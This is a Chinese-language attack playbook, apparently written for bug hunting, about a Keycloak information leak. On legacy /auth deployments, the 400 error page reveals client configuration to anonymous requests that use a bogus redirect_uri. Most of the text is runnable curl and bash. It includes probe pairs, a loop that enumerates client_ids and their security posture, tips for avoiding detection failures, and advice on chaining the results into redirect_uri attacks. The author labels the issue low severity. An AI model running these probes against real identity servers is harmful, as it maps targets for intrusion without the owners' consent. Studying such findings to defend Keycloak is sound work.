# Keycloak 400 错误页内联 kcContext 回显 client 配置块（匿名 client 枚举）

## 前置
- Keycloak **legacy `/auth` 前缀**部署（新版默认 `/realms/...`；先探真实 base path，
  例：`GET /auth/realms/master/.well-known/openid-configuration` 是否 200）。
- 一个**已存在**的 client_id（可从 SPA bundle、登录页表单、`/resources/`、
  `security-admin-console` 等内建名起手）。
- 零账号、零 Cookie、零 Authorization。
- 必须直连：`curl -sk --noproxy '*'`（走平台 mitm 代理会改写/压缩响应 → 假阴性），
  串行 ≥1.5s。

## 复现（三发定性）

```bash
H='https://<keycloak-host>'
R='<realm>'                       # 例：FrontOffice
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
B="$H/auth/realms/$R/protocol/openid-connect/auth"

# ① 阳性：client_id 合法 + redirect_uri 未登记 → 400 错误页
C='<existing-client-id>'
curl -sS -k --noproxy '*' -A "$UA" --max-redirs 0 -D h_exist.txt -o exist.html \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
  "$B?client_id=$C&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Fevil.example%2Fcb&state=probe1"

# 判据：400 + 正文含 client 块
grep -c '"client"' exist.html                    # 期望 ≥1
grep -o '"baseUrl":"[^"]*"' exist.html | head -3
grep -o '"login_theme":"[^"]*"' exist.html
grep -o '"pkce.code.challenge.method":"[^"]*"' exist.html
md5sum exist.html; wc -c < exist.html             # 记录长度/md5 做矩阵
#   期望形态（节选）：
#   "client": {
#     "clientId": "<existing-client-id>", "name": "...", "description": "...",
#     "baseUrl": "https://<spa-host>", "attributes": {
#       "login_theme": "...", "post.logout.redirect.uris": "+",
#       "pkce.code.challenge.method": "S256",
#       "oidc.ciba.grant.enabled": "false",
#       "oauth2.device.authorization.grant.enabled": "false",
#       "backchannel.logout.session.required": "true",
#       "backchannel.logout.revoke.offline.tokens": "false"
#     }
#   }

# ② 阴性对照：不存在的 client_id → 同样 400，但无 client 块
curl -sS -k --noproxy '*' -A "$UA" --max-redirs 0 -o noexist.html \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
  "$B?client_id=zzq-nothing-9910&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Fevil.example%2Fcb&state=probe2"
grep -c '"client"' noexist.html                  # 期望 0 → 差分成立
grep -c 'zzq-nothing-9910' noexist.html          # 期望 0（连 client_id 都不回显）

# ③ 批量枚举（存在性 oracle + 配置姿态一次性收）
for C in account account-console security-admin-console admin-cli realm-management broker \
         <候选 client_id 列表>; do
  out="c_${C}.html"
  code=$(curl -sS -k --noproxy '*' -A "$UA" --max-redirs 0 -o "$out" -w '%{http_code}' \
    "$B?client_id=$C&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Fevil.example%2Fcb&state=x")
  printf '%-32s http=%s size=%-7s clientblock=%s theme=%s pkce=%s\n' \
    "$C" "$code" "$(wc -c < "$out")" "$(grep -c '"client"' "$out")" \
    "$(grep -o '"login_theme":"[^"]*"' "$out" | head -1)" \
    "$(grep -o '"pkce.code.challenge.method":"[^"]*"' "$out" | head -1)"
  sleep 1.6
done
```

## 判据
- **成立**：`client_id` 已存在时 HTTP 400、体积明显更大（本例 30.9KB vs 29.8KB）、
  正文含 `"client": {` 块且带 `attributes`；换不存在 id 时同 400 但
  `grep -c '"client"'` = 0、`client_id` 出现 0 次。
- **不成立**：所有 client_id 都返回 200 登录页（说明 redirect_uri 被接受，走错分支）；
  或 400 页面根本不含 kcContext（自定义错误页主题把它裁掉了）。
- **定级边界**：只读配置面 → low。**不含 `redirectUris`**（白名单本身没泄露），
  服务端在 client 解析成功后才补字段 ⇒ 不是认证绕过，不要写成「可劫持登录」。

## 常见假阴性 / 坑
1. `redirect_uri` 填了已登记值 → 返回 200 登录页，**看不到错误页分支**，必须用未登记主机触发 400。
2. 跟随重定向（不加 `--max-redirs 0`）→ 最终落到别的页面，kcContext 丢失。
3. base path 搞错：新版 Keycloak 是 `/realms/...`，本打法只对 legacy `/auth/realms/...` 生效；
   先跑 `.well-known/openid-configuration` 确认。
4. 走 mitm/企业代理：响应被改写或 gzip 未解 → `grep '"client"'` 恒 0 的假阴性。
5. 自定义 login theme：部分主题不复用 Keycloak 默认错误页模板，可能不渲染 client 块。
6. 只打一个 client 就下结论：本面的价值是**批量枚举**，至少跑完内建 client 清单。

## 复用价值（拿到之后做什么）
1. **client 清单**：`account` / `account-console` / `security-admin-console` / `admin-cli` /
   `realm-management` / `broker` 是 Keycloak 内建名，永远先试；拿到 `baseUrl`
   可定位管理台真实路径（例：`/auth/admin/<realm>/console/`）。
2. **姿态判读**：`pkce.code.challenge.method` 缺失 → 该 client 未强制 PKCE；
   `oauth2.device.authorization.grant.enabled`/`oidc.ciba.grant.enabled` = true 是设备码/CIBA 攻击面；
   `post.logout.redirect.uris` 为 `+` 表示沿用 redirectUris；
   `login_theme` 可用于识别同族/同运营方部署。
3. **与同主机其它面串联**：本面与 wildcard `redirect_uri` 类问题共用同一
   authorization 端点，先枚举 client 再逐个验 redirect 策略，比盲猜高效。